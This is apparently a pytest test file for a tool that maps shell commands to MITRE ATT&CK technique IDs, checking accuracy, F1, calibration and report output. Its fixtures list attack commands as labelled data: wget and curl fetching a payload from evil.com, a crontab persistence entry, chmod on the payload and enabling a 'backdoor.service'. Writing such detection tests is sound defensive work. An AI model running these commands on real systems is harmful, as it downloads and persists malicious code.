"""
Tests for the Validation module.
"""

import pytest
import json
import numpy as np
from unittest.mock import MagicMock, patch
from mitre_auto_mapper.validator import Validator, ValidationResult


class TestValidator:
    """Test cases for Validator."""

    @pytest.fixture
    def ground_truth_data(self, tmp_path):
        """Create sample ground truth data."""
        data = [
            {"command": "wget http://evil.com/payload.sh", "technique_id": "T1105"},
            {"command": "echo '* * * * * /tmp/payload.sh' | crontab -", "technique_id": "T1053.003"},
            {"command": "chmod +x /tmp/payload.sh", "technique_id": "T1222"},
            {"command": "curl -o /tmp/payload.sh http://evil.com/payload.sh", "technique_id": "T1105"},
            {"command": "systemctl enable backdoor.service", "technique_id": "T1543.002"},
        ]
        path = tmp_path / "ground_truth.json"
        with open(path, "w") as f:
            json.dump(data, f)
        return str(path)

    @pytest.fixture
    def validator(self, ground_truth_data):
        return Validator(ground_truth_data)

    def test_load_ground_truth(self, validator):
        """Test loading ground truth data."""
        assert len(validator.ground_truth) == 5

    def test_validate_perfect_predictions(self, validator):
        """Test validation with perfect predictions."""
        predictions = [
            {"command": "wget http://evil.com/payload.sh", "technique_id": "T1105", "confidence": 0.9},
            {"command": "echo '* * * * * /tmp/payload.sh' | crontab -", "technique_id": "T1053.003", "confidence": 0.85},
            {"command": "chmod +x /tmp/payload.sh", "technique_id": "T1222", "confidence": 0.8},
            {"command": "curl -o /tmp/payload.sh http://evil.com/payload.sh", "technique_id": "T1105", "confidence": 0.88},
            {"command": "systemctl enable backdoor.service", "technique_id": "T1543.002", "confidence": 0.92},
        ]

        result = validator.validate(predictions)

        assert result.overall_accuracy == 1.0
        assert result.macro_f1 == 1.0

    def test_validate_with_errors(self, validator):
        """Test validation with some incorrect predictions."""
        predictions = [
            {"command": "wget http://evil.com/payload.sh", "technique_id": "T1105", "confidence": 0.9},
            {"command": "echo '* * * * * /tmp/payload.sh' | crontab -", "technique_id": "T1053.003", "confidence": 0.85},
            {"command": "chmod +x /tmp/payload.sh", "technique_id": "T1105", "confidence": 0.7},  # Wrong!
            {"command": "curl -o /tmp/payload.sh http://evil.com/payload.sh", "technique_id": "T1105", "confidence": 0.88},
            {"command": "systemctl enable backdoor.service", "technique_id": "T1543.002", "confidence": 0.92},
        ]

        result = validator.validate(predictions)

        assert result.overall_accuracy == 0.8  # 4/5 correct
        assert result.macro_f1 < 1.0

    def test_confidence_calibration(self, validator):
        """Test confidence calibration analysis."""
        predictions = [
            {"command": "wget http://evil.com/payload.sh", "technique_id": "T1105", "confidence": 0.95},
            {"command": "echo '* * * * * /tmp/payload.sh' | crontab -", "technique_id": "T1053.003", "confidence": 0.95},
            {"command": "chmod +x /tmp/payload.sh", "technique_id": "T1222", "confidence": 0.95},
            {"command": "curl -o /tmp/payload.sh http://evil.com/payload.sh", "technique_id": "T1105", "confidence": 0.95},
            {"command": "systemctl enable backdoor.service", "technique_id": "T1543.002", "confidence": 0.95},
        ]

        result = validator.validate(predictions)

        assert "expected_calibration_error" in result.confidence_calibration
        assert "bin_analysis" in result.confidence_calibration

    def test_per_technique_metrics(self, validator):
        """Test per-technique metric calculation."""
        predictions = [
            {"command": "wget http://evil.com/payload.sh", "technique_id": "T1105", "confidence": 0.9},
            {"command": "curl -o /tmp/payload.sh http://evil.com/payload.sh", "technique_id": "T1105", "confidence": 0.88},
        ]

        result = validator.validate(predictions)

        assert "T1105" in result.per_technique_metrics
        metrics = result.per_technique_metrics["T1105"]
        assert "precision" in metrics
        assert "recall" in metrics
        assert "f1" in metrics
        assert "support" in metrics

    def test_generate_report(self, validator):
        """Test text report generation."""
        predictions = [
            {"command": "wget http://evil.com/payload.sh", "technique_id": "T1105", "confidence": 0.9},
        ]

        result = validator.validate(predictions)
        report = validator.generate_report(result)

        assert "Validation Report" in report
        assert "Accuracy" in report
        assert "T1105" in report

    def test_visualization_generation(self, validator, tmp_path):
        """Test visualization generation."""
        predictions = [
            {"command": "wget http://evil.com/payload.sh", "technique_id": "T1105", "confidence": 0.9},
            {"command": "echo '* * * * * /tmp/payload.sh' | crontab -", "technique_id": "T1053.003", "confidence": 0.85},
            {"command": "chmod +x /tmp/payload.sh", "technique_id": "T1222", "confidence": 0.8},
        ]

        output_dir = tmp_path / "validation_output"
        result = validator.validate(predictions, output_dir=str(output_dir))

        # Check that visualization files were created
        assert (output_dir / "per_technique_f1.png").exists()
        assert (output_dir / "confidence_calibration.png").exists()
